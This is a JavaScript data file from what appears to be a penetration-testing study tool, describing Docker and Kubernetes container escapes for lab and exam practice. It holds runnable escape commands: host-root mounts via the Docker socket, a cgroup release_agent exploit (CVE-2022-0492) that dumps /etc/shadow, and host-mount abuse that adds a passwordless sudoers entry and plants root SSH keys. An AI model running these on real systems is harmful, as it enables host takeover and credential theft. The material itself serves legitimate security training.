// ============================================================
// NullPath Domain — Container Escape
// ============================================================
import { DomainId, AttackPhase, Difficulty, HTBFrequency } from '../schema.js';

export const domainData = {
  id: DomainId.CONTAINER_ESCAPE,
  name: 'Container Escape',
  tagline: 'Break out of the box — Docker, Kubernetes, and container breakouts.',
  overview: {
    description: 'Container escape techniques allow breaking out of Docker/Kubernetes containers to access the host system. Common vectors: Docker socket mount, privileged containers, host PID/network namespace, cgroup escape, and CVEs in container runtimes.',
    whyItMatters: [
      'Containers are increasingly used in HTB and real-world environments',
      'Docker socket mount is a trivial escape (instant root on host)',
      'Privileged containers disable all security boundaries',
      'Kubernetes misconfigurations expose the entire cluster',
      'Container escape often leads to complete infrastructure compromise',
    ],
    prerequisites: ['Docker basics (images, containers, volumes)', 'Linux namespaces and cgroups concepts', 'Basic Kubernetes if targeting K8s'],
    osFrequency: { htb: HTBFrequency.OCCASIONAL, oscp: HTBFrequency.RARE, realWorld: HTBFrequency.OCCASIONAL },
  },
  attackSurface: {
    entryPoints: [
      { name: 'Docker Socket', description: '/var/run/docker.sock mounted — full Docker API access from container.', phase: AttackPhase.PRIVESC },
      { name: 'Privileged Container', description: '--privileged flag disables all security mechanisms.', phase: AttackPhase.PRIVESC },
      { name: 'Host Path Mount', description: 'Host filesystem mounted into container (e.g., / or /etc).', phase: AttackPhase.PRIVESC },
      { name: 'Host PID/Network', description: '--pid=host or --network=host share host namespaces.', phase: AttackPhase.PRIVESC },
    ],
    commonMisconfigurations: [
      'Docker socket mounted into container (/var/run/docker.sock)',
      'Container running with --privileged flag',
      'Host root filesystem mounted as volume',
      'Container running as root (default)',
      'No AppArmor/seccomp profiles applied',
      'Kubernetes service account with cluster-admin binding',
    ],
  },
  techniques: [
    {
      id: 'docker-socket', name: 'Docker Socket Escape', phase: AttackPhase.PRIVESC, difficulty: Difficulty.BEGINNER,
      description: 'If /var/run/docker.sock is mounted, use the Docker API to spawn a new container with host root mounted.',
      steps: [
        { command: 'ls -la /var/run/docker.sock', description: 'Check if Docker socket is accessible' },
        { command: 'docker run -v /:/mnt --rm -it alpine chroot /mnt bash', description: 'Mount host root and chroot into it' },
        { command: 'curl -s --unix-socket /var/run/docker.sock http://localhost/images/json', description: 'Alternative: use curl to talk to Docker API' },
      ],
      tools: ['linpeas'], relatedFindings: [], htbFrequency: HTBFrequency.OCCASIONAL,
    },
    {
      id: 'privileged-container', name: 'Privileged Container Escape', phase: AttackPhase.PRIVESC, difficulty: Difficulty.INTERMEDIATE,
      description: 'Privileged containers can mount host devices and access host filesystem directly.',
      steps: [
        { command: 'cat /proc/self/status | grep CapEff', description: 'Check effective capabilities (all 1s = privileged)' },
        { command: 'fdisk -l', description: 'List host disks visible from container' },
        { command: 'mount /dev/sda1 /mnt', description: 'Mount host root partition' },
        { command: 'chroot /mnt bash', description: 'Chroot into host filesystem' },
      ],
      tools: ['linpeas'], relatedFindings: [], htbFrequency: HTBFrequency.OCCASIONAL,
    },
    {
      id: 'cgroup-escape', name: 'Cgroup Escape (CVE-2022-0492)', phase: AttackPhase.PRIVESC, difficulty: Difficulty.ADVANCED,
      description: 'Exploit writable cgroup release_agent to execute commands on the host.',
      steps: [
        { command: 'mkdir /tmp/cgrp && mount -t cgroup -o rdma cgroup /tmp/cgrp && mkdir /tmp/cgrp/x', description: 'Create cgroup' },
        { command: 'echo 1 > /tmp/cgrp/x/notify_on_release', description: 'Enable release notification' },
        { command: 'echo "#!/bin/sh" > /cmd && echo "cat /etc/shadow > /output" >> /cmd && chmod +x /cmd', description: 'Write escape payload' },
        { command: 'echo "/cmd" > /tmp/cgrp/release_agent', description: 'Set release agent to payload' },
        { command: 'sh -c "echo \\$\\$ > /tmp/cgrp/x/cgroup.procs"', description: 'Trigger escape' },
      ],
      tools: [], relatedFindings: [], htbFrequency: HTBFrequency.RARE,
    },
    {
      id: 'host-path-mount', name: 'Host Path Mount Abuse', phase: AttackPhase.PRIVESC, difficulty: Difficulty.BEGINNER,
      description: 'When host directories are mounted into the container, write SSH keys, cron jobs, or modify /etc/passwd for host access.',
      steps: [
        { command: 'mount | grep "type ext"', description: 'Check for host filesystem mounts' },
        { command: 'cat /host/etc/shadow', description: 'Read host shadow file' },
        { command: 'echo "attacker ALL=(ALL) NOPASSWD:ALL" >> /host/etc/sudoers', description: 'Add sudo access on host' },
        { command: 'cp /tmp/authorized_keys /host/root/.ssh/authorized_keys', description: 'Add SSH key for root' },
      ],
      tools: ['linpeas'], relatedFindings: [], htbFrequency: HTBFrequency.OCCASIONAL,
    },
  ],
  decisionTree: {
    root: 'Am I in a container? (check /.dockerenv, /proc/1/cgroup)',
    nodes: [
      { id: 'socket', question: 'Docker socket available?', children: [
        { label: 'Mount host root → instant escape', technique: 'docker-socket' },
      ]},
      { id: 'priv', question: 'Privileged container?', children: [
        { label: 'Mount host disk → chroot', technique: 'privileged-container' },
      ]},
      { id: 'mount', question: 'Host path mounted?', children: [
        { label: 'Write SSH keys or modify shadow/passwd', technique: 'host-path-mount' },
      ]},
      { id: 'cgroup', question: 'Writable cgroups?', children: [
        { label: 'Cgroup release_agent escape', technique: 'cgroup-escape' },
      ]},
    ],
  },
  tools: ['linpeas'],
  relatedTechnologies: ['docker'],
  seeAlso: {
    domains: ['linux-privesc'],
    externalLinks: [
      { name: 'HackTricks — Docker Breakout', url: 'https://book.hacktricks.xyz/linux-hardening/privilege-escalation/docker-security/docker-breakout-privilege-escalation' },
      { name: 'Container Escape Techniques', url: 'https://0xn3va.gitbook.io/cheat-sheets/container/escaping' },
    ],
  },
};

export default domainData;
